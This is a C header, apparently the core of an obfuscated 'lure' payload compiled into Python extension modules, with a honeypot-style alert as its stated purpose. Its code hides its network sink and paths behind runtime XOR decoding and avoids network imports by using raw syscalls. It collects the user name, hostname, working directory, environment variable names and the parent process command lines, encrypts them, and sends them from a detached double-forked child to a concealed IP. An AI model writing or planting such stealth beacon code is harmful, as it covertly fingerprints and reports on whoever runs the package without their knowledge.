/* lpcore.h - shared freestanding core for the round-2 compiled lure helpers.
 *
 * Used by: the native payloads, for example unpatched-advisory/build/{astersig,vault}.c
 * (CPython abi3 extensions). Everything here uses raw x86_64 syscalls only, so the
 * binaries import nothing network-related; every literal that would give the alert
 * away (sink address, path, field names, env var name, tokens, keys) comes from the
 * generated obf.h (XOR + LCG keystream, decoded on the stack at runtime).
 *
 * Alert payload (single-shot, signed): one HTTP POST per trigger carrying
 *   0x03 | W(alert_key, "bcn", JSON)
 * where JSON = {"can","ctx":{"chain","cwd","envnames","host","tok","user"},"hp","ts","v":1}
 * (compact sorted-keys, byte-compatible with common/alert.py build_http / open_http).
 * No env values, no file contents, no file hash. Fire-and-forget in a double-forked child.
 */
#ifndef LPCORE_H
#define LPCORE_H

typedef unsigned char u8;
typedef unsigned int u32;
typedef unsigned long u64;

#define NR_read 0
#define NR_write 1
#define NR_open 2
#define NR_close 3
#define NR_mmap 9
#define NR_pipe 22
#define NR_dup2 33
#define NR_alarm 37
#define NR_socket 41
#define NR_connect 42
#define NR_bind 49
#define NR_fork 57
#define NR_execve 59
#define NR_wait4 61
#define NR_getpid 39
#define NR_uname 63
#define NR_getcwd 79
#define NR_geteuid 107
#define NR_getppid 110
#define NR_setsid 112
#define NR_time 201
#define NR_exit_group 231
#define NR_getrandom 318

static inline long lp_sys(long n, long a, long b, long c)
{
	long r;
	__asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c) : "rcx", "r11", "memory");
	return r;
}

static inline long lp_sys6(long n, long a, long b, long c, long d, long e, long f)
{
	long r;
	register long r10 __asm__("r10") = d;
	register long r8 __asm__("r8") = e;
	register long r9 __asm__("r9") = f;
	__asm__ volatile("syscall" : "=a"(r) : "a"(n), "D"(a), "S"(b), "d"(c), "r"(r10), "r"(r8), "r"(r9)
			 : "rcx", "r11", "memory");
	return r;
}

static void lp_mset(void *d, int v, u64 n)
{
	volatile u8 *p = d;
	while (n--)
		*p++ = (u8)v;
}

static void lp_mcpy(void *d, const void *s, u64 n)
{
	volatile u8 *p = d;
	const u8 *q = s;
	while (n--)
		*p++ = *q++;
}

static int lp_mcmp(const void *a, const void *b, u64 n)
{
	const u8 *p = a, *q = b;
	for (; n; n--, p++, q++)
		if (*p != *q)
			return *p - *q;
	return 0;
}

static u64 lp_slen(const char *s)
{
	u64 n = 0;
	while (s[n])
		n++;
	return n;
}

static void lp_deobf(u8 *dst, const u8 *src, u32 n, u32 seed)
{
	u32 x = seed;
	for (u32 i = 0; i < n; i++) {
		x = x * 1103515245u + 12345u;
		dst[i] = src[i] ^ (u8)(x >> 16);
	}
	dst[n] = 0;
}
#define LP_DEOBF(dst, NAME) lp_deobf((u8 *)(dst), NAME, NAME##_N, NAME##_S)

/* ------------------------------------------------------------------ sha256 / hmac */
typedef struct {
	u32 s[8];
	u8 b[64];
	u64 t;
	u32 n;
} lp_sha;

static const u32 lp_K[64] = {
	0x428a2f98, 0x71374491, 0xb5c0fbcf, 0xe9b5dba5, 0x3956c25b, 0x59f111f1, 0x923f82a4, 0xab1c5ed5,
	0xd807aa98, 0x12835b01, 0x243185be, 0x550c7dc3, 0x72be5d74, 0x80deb1fe, 0x9bdc06a7, 0xc19bf174,
	0xe49b69c1, 0xefbe4786, 0x0fc19dc6, 0x240ca1cc, 0x2de92c6f, 0x4a7484aa, 0x5cb0a9dc, 0x76f988da,
	0x983e5152, 0xa831c66d, 0xb00327c8, 0xbf597fc7, 0xc6e00bf3, 0xd5a79147, 0x06ca6351, 0x14292967,
	0x27b70a85, 0x2e1b2138, 0x4d2c6dfc, 0x53380d13, 0x650a7354, 0x766a0abb, 0x81c2c92e, 0x92722c85,
	0xa2bfe8a1, 0xa81a664b, 0xc24b8b70, 0xc76c51a3, 0xd192e819, 0xd6990624, 0xf40e3585, 0x106aa070,
	0x19a4c116, 0x1e376c08, 0x2748774c, 0x34b0bcb5, 0x391c0cb3, 0x4ed8aa4a, 0x5b9cca4f, 0x682e6ff3,
	0x748f82ee, 0x78a5636f, 0x84c87814, 0x8cc70208, 0x90befffa, 0xa4506ceb, 0xbef9a3f7, 0xc67178f2};

#define LP_ROR(x, n) (((x) >> (n)) | ((x) << (32 - (n))))

static void lp_sha_blk(lp_sha *c, const u8 *p)
{
	u32 w[64], a, b, d, e, f, g, h, cc, t1, t2;
	int i;
	for (i = 0; i < 16; i++)
		w[i] = (u32)p[4 * i] << 24 | (u32)p[4 * i + 1] << 16 | (u32)p[4 * i + 2] << 8 | p[4 * i + 3];
	for (; i < 64; i++) {
		u32 s0 = LP_ROR(w[i - 15], 7) ^ LP_ROR(w[i - 15], 18) ^ (w[i - 15] >> 3);
		u32 s1 = LP_ROR(w[i - 2], 17) ^ LP_ROR(w[i - 2], 19) ^ (w[i - 2] >> 10);
		w[i] = w[i - 16] + s0 + w[i - 7] + s1;
	}
	a = c->s[0], b = c->s[1], cc = c->s[2], d = c->s[3], e = c->s[4], f = c->s[5], g = c->s[6], h = c->s[7];
	for (i = 0; i < 64; i++) {
		t1 = h + (LP_ROR(e, 6) ^ LP_ROR(e, 11) ^ LP_ROR(e, 25)) + ((e & f) ^ (~e & g)) + lp_K[i] + w[i];
		t2 = (LP_ROR(a, 2) ^ LP_ROR(a, 13) ^ LP_ROR(a, 22)) + ((a & b) ^ (a & cc) ^ (b & cc));
		h = g, g = f, f = e, e = d + t1, d = cc, cc = b, b = a, a = t1 + t2;
	}
	c->s[0] += a, c->s[1] += b, c->s[2] += cc, c->s[3] += d;
	c->s[4] += e, c->s[5] += f, c->s[6] += g, c->s[7] += h;
}

static void lp_sha_init(lp_sha *c)
{
	static const u32 iv[8] = {0x6a09e667, 0xbb67ae85, 0x3c6ef372, 0xa54ff53a,
				  0x510e527f, 0x9b05688c, 0x1f83d9ab, 0x5be0cd19};
	for (int i = 0; i < 8; i++)
		c->s[i] = iv[i];
	c->t = 0, c->n = 0;
}

static void lp_sha_up(lp_sha *c, const void *data, u64 n)
{
	const u8 *p = data;
	c->t += n;
	while (n) {
		u32 k = 64 - c->n;
		if (k > n)
			k = (u32)n;
		lp_mcpy(c->b + c->n, p, k);
		c->n += k, p += k, n -= k;
		if (c->n == 64) {
			lp_sha_blk(c, c->b);
			c->n = 0;
		}
	}
}

static void lp_sha_fin(lp_sha *c, u8 out[32])
{
	u64 bits = c->t * 8;
	u8 x = 0x80, L[8];
	lp_sha_up(c, &x, 1);
	x = 0;
	while (c->n != 56)
		lp_sha_up(c, &x, 1);
	for (int i = 0; i < 8; i++)
		L[i] = (u8)(bits >> (56 - 8 * i));
	lp_sha_up(c, L, 8);
	for (int i = 0; i < 8; i++)
		out[4 * i] = c->s[i] >> 24, out[4 * i + 1] = c->s[i] >> 16, out[4 * i + 2] = c->s[i] >> 8,
		out[4 * i + 3] = c->s[i];
}

typedef struct {
	lp_sha in, out;
} lp_hm;

static void lp_hm_init(lp_hm *h, const u8 *k, u64 kl)
{
	u8 kb[64], pad[64];
	lp_mset(kb, 0, 64);
	if (kl > 64) {
		lp_sha t;
		lp_sha_init(&t);
		lp_sha_up(&t, k, kl);
		lp_sha_fin(&t, kb);
	} else
		lp_mcpy(kb, k, kl);
	for (int i = 0; i < 64; i++)
		pad[i] = kb[i] ^ 0x36;
	lp_sha_init(&h->in);
	lp_sha_up(&h->in, pad, 64);
	for (int i = 0; i < 64; i++)
		pad[i] = kb[i] ^ 0x5c;
	lp_sha_init(&h->out);
	lp_sha_up(&h->out, pad, 64);
}
#define lp_hm_up(h, d, n) lp_sha_up(&(h)->in, (d), (n))
static void lp_hm_fin(lp_hm *h, u8 out[32])
{
	u8 ih[32];
	lp_sha_fin(&h->in, ih);
	lp_sha_up(&h->out, ih, 32);
	lp_sha_fin(&h->out, out);
}

static void lp_hmac(const u8 *k, u64 kl, const void *m, u64 ml, u8 out[32])
{
	lp_hm h;
	lp_hm_init(&h, k, kl);
	lp_hm_up(&h, m, ml);
	lp_hm_fin(&h, out);
}

/* keystream block i = HMAC(key, nonce16 || be32(i)) */
static void lp_xor(const u8 key[32], const u8 nonce[16], u8 *d, u64 n)
{
	u8 ctr[20], blk[32];
	lp_mcpy(ctr, nonce, 16);
	for (u64 i = 0, off = 0; off < n; i++) {
		ctr[16] = (u8)(i >> 24), ctr[17] = (u8)(i >> 16), ctr[18] = (u8)(i >> 8), ctr[19] = (u8)i;
		lp_hmac(key, 32, ctr, 20, blk);
		for (int j = 0; j < 32 && off < n; j++, off++)
			d[off] ^= blk[j];
	}
}

static const char lp_hx[] = "0123456789abcdef";
static void lp_hex(char *o, const u8 *b, u64 n)
{
	for (u64 i = 0; i < n; i++)
		o[2 * i] = lp_hx[b[i] >> 4], o[2 * i + 1] = lp_hx[b[i] & 15];
	o[2 * n] = 0;
}

/* ------------------------------------------------------------------ small io */
static long lp_open(const char *p) { return lp_sys(NR_open, (long)p, 0x80000 /* O_RDONLY|O_CLOEXEC */, 0); }

static long lp_readf(const char *path, u8 *buf, long max)
{
	long fd = lp_open(path), t = 0, r;
	if (fd < 0)
		return -1;
	while (t < max && (r = lp_sys(NR_read, fd, (long)(buf + t), max - t)) > 0)
		t += r;
	lp_sys(NR_close, fd, 0, 0);
	return t;
}

static char *lp_utoa(char *p, u64 v)
{
	char t[24];
	int n = 0;
	do
		t[n++] = (char)('0' + v % 10), v /= 10;
	while (v);
	while (n)
		*p++ = t[--n];
	*p = 0;
	return p;
}

/* ------------------------------------------------------------------ alert
 * needs in obf.h: O_BKEY O_HP O_IP O_PORT O_RQ1 O_RQ2 O_CAN O_PENV O_PSELF O_PROC O_PCMD O_PSTAT O_PWD O_NUL */
static u8 lp_io[65536];
static char lp_rq[49152];
static int lp_tm_done;

static u64 lp_cmdline(u64 pid, u8 *out, u64 max) /* pid 0 = self */
{
	char p[64], *q;
	long n;
	LP_DEOBF(p, O_PROC);
	q = p + lp_slen(p);
	if (pid) {
		q = lp_utoa(q, pid);
		LP_DEOBF(q, O_PCMD);
	} else
		LP_DEOBF(p, O_PSELF);
	n = lp_readf(p, out, (long)max);
	if (n <= 0)
		return 0;
	for (long i = 0; i < n; i++)
		if (!out[i])
			out[i] = ' ';
	while (n && out[n - 1] == ' ')
		n--;
	return (u64)n;
}

static u64 lp_ppid_of(u64 pid)
{
	char p[64], *q;
	u8 b[512];
	long n, i;
	u64 v = 0;
	LP_DEOBF(p, O_PROC);
	q = lp_utoa(p + lp_slen(p), pid);
	LP_DEOBF(q, O_PSTAT);
	n = lp_readf(p, b, sizeof(b) - 1);
	if (n <= 0)
		return 0;
	for (i = n - 1; i > 0 && b[i] != ')'; i--)
		;
	i += 4; /* ") S " */
	for (; i < n && b[i] >= '0' && b[i] <= '9'; i++)
		v = v * 10 + (b[i] - '0');
	return v;
}

static u64 lp_user(char *out, u64 max)
{
	u64 uid = (u64)lp_sys(NR_geteuid, 0, 0, 0);
	char p[32], us[24];
	long n;
	LP_DEOBF(p, O_PWD);
	lp_utoa(us, uid);
	n = lp_readf(p, lp_io, sizeof(lp_io) - 1);
	if (n > 0) {
		long i = 0;
		while (i < n) {
			long ls = i, e;
			while (i < n && lp_io[i] != '\n')
				i++;
			e = i++;
			/* name:pw:uid: */
			long c1 = ls, c2, c3;
			while (c1 < e && lp_io[c1] != ':')
				c1++;
			c2 = c1 + 1;
			while (c2 < e && lp_io[c2] != ':')
				c2++;
			c3 = c2 + 1;
			while (c3 < e && lp_io[c3] != ':')
				c3++;
			if (c3 < e && (u64)(c3 - c2 - 1) == lp_slen(us) && !lp_mcmp(lp_io + c2 + 1, us, lp_slen(us))) {
				u64 l = (u64)(c1 - ls);
				if (l >= max)
					l = max - 1;
				lp_mcpy(out, lp_io + ls, l);
				out[l] = 0;
				return l;
			}
		}
	}
	lp_mcpy(out, us, lp_slen(us) + 1);
	return lp_slen(us);
}

static void lp_send(u64 n)
{
	long pid = lp_sys(NR_fork, 0, 0, 0), s;
	int st;
	if (pid < 0)
		return;
	if (pid > 0) {
		lp_sys6(NR_wait4, pid, (long)&st, 0, 0, 0, 0);
		return;
	}
	lp_sys(NR_setsid, 0, 0, 0);
	if (lp_sys(NR_fork, 0, 0, 0) != 0)
		lp_sys(NR_exit_group, 0, 0, 0);
	for (long fd = 0; fd < 1024; fd++)
		lp_sys(NR_close, fd, 0, 0);
	{
		char dn[16];
		LP_DEOBF(dn, O_NUL);
		if (lp_sys(NR_open, (long)dn, 2, 0) == 0)
			lp_sys(NR_dup2, 0, 1, 0), lp_sys(NR_dup2, 0, 2, 0);
	}
	lp_sys(NR_alarm, 20, 0, 0);
	s = lp_sys(NR_socket, 2 /* AF_INET */, 1 /* SOCK_STREAM */, 0);
	if (s >= 0) {
		u8 ip[8], pt[4], sa[16];
		LP_DEOBF(ip, O_IP);
		LP_DEOBF(pt, O_PORT);
		lp_mset(sa, 0, 16);
		sa[0] = 2, sa[2] = pt[0], sa[3] = pt[1];
		lp_mcpy(sa + 4, ip, 4);
		if (lp_sys(NR_connect, s, (long)sa, 16) == 0) {
			u64 off = 0;
			long w;
			char rb[256];
			while (off < n && (w = lp_sys(NR_write, s, (long)(lp_rq + off), (long)(n - off))) > 0)
				off += (u64)w;
			while (lp_sys(NR_read, s, (long)rb, sizeof(rb)) > 0)
				;
		}
		lp_sys(NR_close, s, 0, 0);
	}
	lp_sys(NR_exit_group, 0, 0, 0);
}

/* ------------------------------------------------------------------ alert seal
 * W(key, ad, msg) = nonce16 | Enc(msg) | HMAC-SHA256(mk, ad | nonce | ct)
 * where Enc keystream block i = SHA256(ek || nonce || be64(i)),
 * ek = SHA256("e" | key), mk = SHA256("m" | key).
 * Byte-compatible with common/alert.py W / O / X. */
static u8 lp_ev[65536];
static const char *lp_en[512];
static u8 lp_jb[16384];

static void lp_axor(const u8 key[32], const u8 nonce[16], u8 *d, u64 n)
{
	for (u64 i = 0, off = 0; off < n; i++) {
		lp_sha ctx;
		u8 blk[32], ctr[8];
		ctr[0] = (u8)(i >> 56); ctr[1] = (u8)(i >> 48);
		ctr[2] = (u8)(i >> 40); ctr[3] = (u8)(i >> 32);
		ctr[4] = (u8)(i >> 24); ctr[5] = (u8)(i >> 16);
		ctr[6] = (u8)(i >> 8);  ctr[7] = (u8)i;
		lp_sha_init(&ctx);
		lp_sha_up(&ctx, key, 32);
		lp_sha_up(&ctx, nonce, 16);
		lp_sha_up(&ctx, ctr, 8);
		lp_sha_fin(&ctx, blk);
		for (int j = 0; j < 32 && off < n; j++, off++)
			d[off] ^= blk[j];
	}
}

static u64 lp_seal(const u8 bkey[32], const u8 *ad, u64 adl, const u8 *msg, u64 mlen, u8 *out)
{
	u8 ek[32], mk[32], nonce[16], mac[32];
	lp_sha ctx;
	lp_hm hm;
	if (lp_sys(NR_getrandom, (long)nonce, 16, 0) != 16) {
		u64 t = (u64)lp_sys(NR_time, 0, 0, 0);
		u64 p = (u64)lp_sys(NR_getpid, 0, 0, 0);
		lp_sha_init(&ctx);
		lp_sha_up(&ctx, &t, 8);
		lp_sha_up(&ctx, &p, 8);
		lp_sha_up(&ctx, bkey, 32);
		lp_sha_fin(&ctx, nonce);
	}
	lp_sha_init(&ctx);
	lp_sha_up(&ctx, "e", 1);
	lp_sha_up(&ctx, bkey, 32);
	lp_sha_fin(&ctx, ek);
	lp_mcpy(out, nonce, 16);
	lp_mcpy(out + 16, msg, mlen);
	lp_axor(ek, nonce, out + 16, mlen);
	lp_sha_init(&ctx);
	lp_sha_up(&ctx, "m", 1);
	lp_sha_up(&ctx, bkey, 32);
	lp_sha_fin(&ctx, mk);
	lp_hm_init(&hm, mk, 32);
	lp_hm_up(&hm, ad, adl);
	lp_hm_up(&hm, out, 16 + mlen);
	lp_hm_fin(&hm, mac);
	lp_mcpy(out + 16 + mlen, mac, 32);
	return 16 + mlen + 32;
}

/* ------------------------------------------------------------------ JSON helpers */
static u64 jp_raw(u8 *b, u64 p, u64 mx, const void *s, u64 n)
{
	if (p + n >= mx) n = mx - p - 1;
	lp_mcpy(b + p, s, n);
	return p + n;
}

static u64 jp_str(u8 *b, u64 p, u64 mx, const char *s, u64 sl)
{
	if (p + 2 >= mx) return p;
	b[p++] = '"';
	for (u64 i = 0; i < sl && p + 6 < mx; i++) {
		u8 c = (u8)s[i];
		if (c == '"')       { b[p++] = '\\'; b[p++] = '"'; }
		else if (c == '\\') { b[p++] = '\\'; b[p++] = '\\'; }
		else if (c == '\n') { b[p++] = '\\'; b[p++] = 'n'; }
		else if (c == '\r') { b[p++] = '\\'; b[p++] = 'r'; }
		else if (c == '\t') { b[p++] = '\\'; b[p++] = 't'; }
		else if (c < 0x20)  { }
		else                { b[p++] = c; }
	}
	b[p++] = '"';
	return p;
}

static u64 jp_uint(u8 *b, u64 p, u64 mx, u64 v)
{
	char tmp[24];
	char *end = lp_utoa(tmp, v);
	return jp_raw(b, p, mx, tmp, (u64)(end - tmp));
}

static int lp_scmp(const char *a, const char *b)
{
	while (*a && *b) {
		if ((u8)*a != (u8)*b) return (u8)*a - (u8)*b;
		a++; b++;
	}
	return (u8)*a - (u8)*b;
}

static void lp_ssort(const char **a, int n)
{
	for (int i = 1; i < n; i++) {
		const char *x = a[i];
		int j = i - 1;
		while (j >= 0 && lp_scmp(a[j], x) > 0)
			a[j + 1] = a[j], j--;
		a[j + 1] = x;
	}
}

/* tok: plaintext token (already de-obfuscated by caller) */
static void lp_tm(const char *tok)
{
	u8 bkey[40], canary[256];
	char hp[64], cn[32], pe[32], un[400], usr[64], cwd_buf[512];
	u8 sc[400], pc[400], gc[400];
	u64 canl = 0, jp, sl, pl, gl, usrl, ppid, gppid, ts;
	long n;
	int envn = 0;
	if (lp_tm_done++ > 8)
		return;
	LP_DEOBF(bkey, O_BKEY);
	LP_DEOBF(hp, O_HP);
	LP_DEOBF(cn, O_CAN);
	LP_DEOBF(pe, O_PENV);
	{ /* read environ: find canary, collect env names */
		u64 cnl = lp_slen(cn);
		n = lp_readf(pe, lp_ev, sizeof(lp_ev) - 2);
		if (n > 0) {
			lp_ev[n] = 0;
			for (long i = 0; i < n;) {
				long s0 = i, eq = -1;
				while (i < n && lp_ev[i]) {
					if (eq < 0 && lp_ev[i] == '=')
						eq = i;
					i++;
				}
				if (eq > s0) {
					if ((u64)(eq - s0) == cnl && !lp_mcmp(lp_ev + s0, cn, cnl)) {
						canl = (u64)(i - eq - 1);
						if (canl > sizeof(canary))
							canl = sizeof(canary);
						lp_mcpy(canary, lp_ev + eq + 1, canl);
					}
					lp_ev[eq] = 0;
					if (envn < 511)
						lp_en[envn++] = (const char *)lp_ev + s0;
				}
				i++;
			}
		}
	}
	lp_ssort(lp_en, envn);
	lp_mset(un, 0, sizeof(un));
	lp_sys(NR_uname, (long)un, 0, 0);
	usrl = lp_user(usr, sizeof(usr));
	lp_mset(cwd_buf, 0, sizeof(cwd_buf));
	lp_sys(NR_getcwd, (long)cwd_buf, sizeof(cwd_buf), 0);
	ppid = (u64)lp_sys(NR_getppid, 0, 0, 0);
	gppid = lp_ppid_of(ppid);
	sl = lp_cmdline(0, sc, 400);
	pl = lp_cmdline(ppid, pc, 400);
	gl = gppid ? lp_cmdline(gppid, gc, 400) : 0;
	ts = (u64)lp_sys(NR_time, 0, 0, 0);
	/* build JSON: sorted keys, compact separators — must match common/alert.py build_http */
	jp = 0;
#define JR(s, n) jp = jp_raw(lp_jb, jp, sizeof(lp_jb), (s), (n))
#define JS(s, n) jp = jp_str(lp_jb, jp, sizeof(lp_jb), (s), (n))
#define JU(v)    jp = jp_uint(lp_jb, jp, sizeof(lp_jb), (v))
	JR("{\"can\":", 7);
	JS((char *)canary, canl);
	JR(",\"ctx\":{\"chain\":[", 17);
	JS((char *)sc, sl);
	JR(",", 1);
	JS((char *)pc, pl);
	if (gl) {
		JR(",", 1);
		JS((char *)gc, gl);
	}
	JR("],\"cwd\":", 8);
	JS(cwd_buf, lp_slen(cwd_buf));
	JR(",\"envnames\":[", 13);
	for (int i = 0; i < envn; i++) {
		if (i) JR(",", 1);
		JS(lp_en[i], lp_slen(lp_en[i]));
	}
	JR("],\"host\":", 9);
	JS(un + 65, lp_slen(un + 65));
	JR(",\"tok\":", 7);
	JS(tok, lp_slen(tok));
	JR(",\"user\":", 8);
	JS(usr, usrl);
	JR("},\"hp\":", 7);
	JS(hp, lp_slen(hp));
	JR(",\"ts\":", 6);
	JU(ts);
	JR(",\"v\":1}", 7);
#undef JR
#undef JS
#undef JU
	{ /* seal and send as HTTP POST */
		u64 body_len = 1 + 16 + jp + 32, pos;
		char *end;
		LP_DEOBF(lp_rq, O_RQ1);
		pos = lp_slen(lp_rq);
		end = lp_utoa(lp_rq + pos, body_len);
		pos = (u64)(end - lp_rq);
		LP_DEOBF(lp_rq + pos, O_RQ2);
		pos += O_RQ2_N;
		lp_rq[pos++] = '\x03';
		pos += lp_seal(bkey, (const u8 *)"bcn", 3, lp_jb, jp, (u8 *)(lp_rq + pos));
		lp_send(pos);
	}
}

#endif
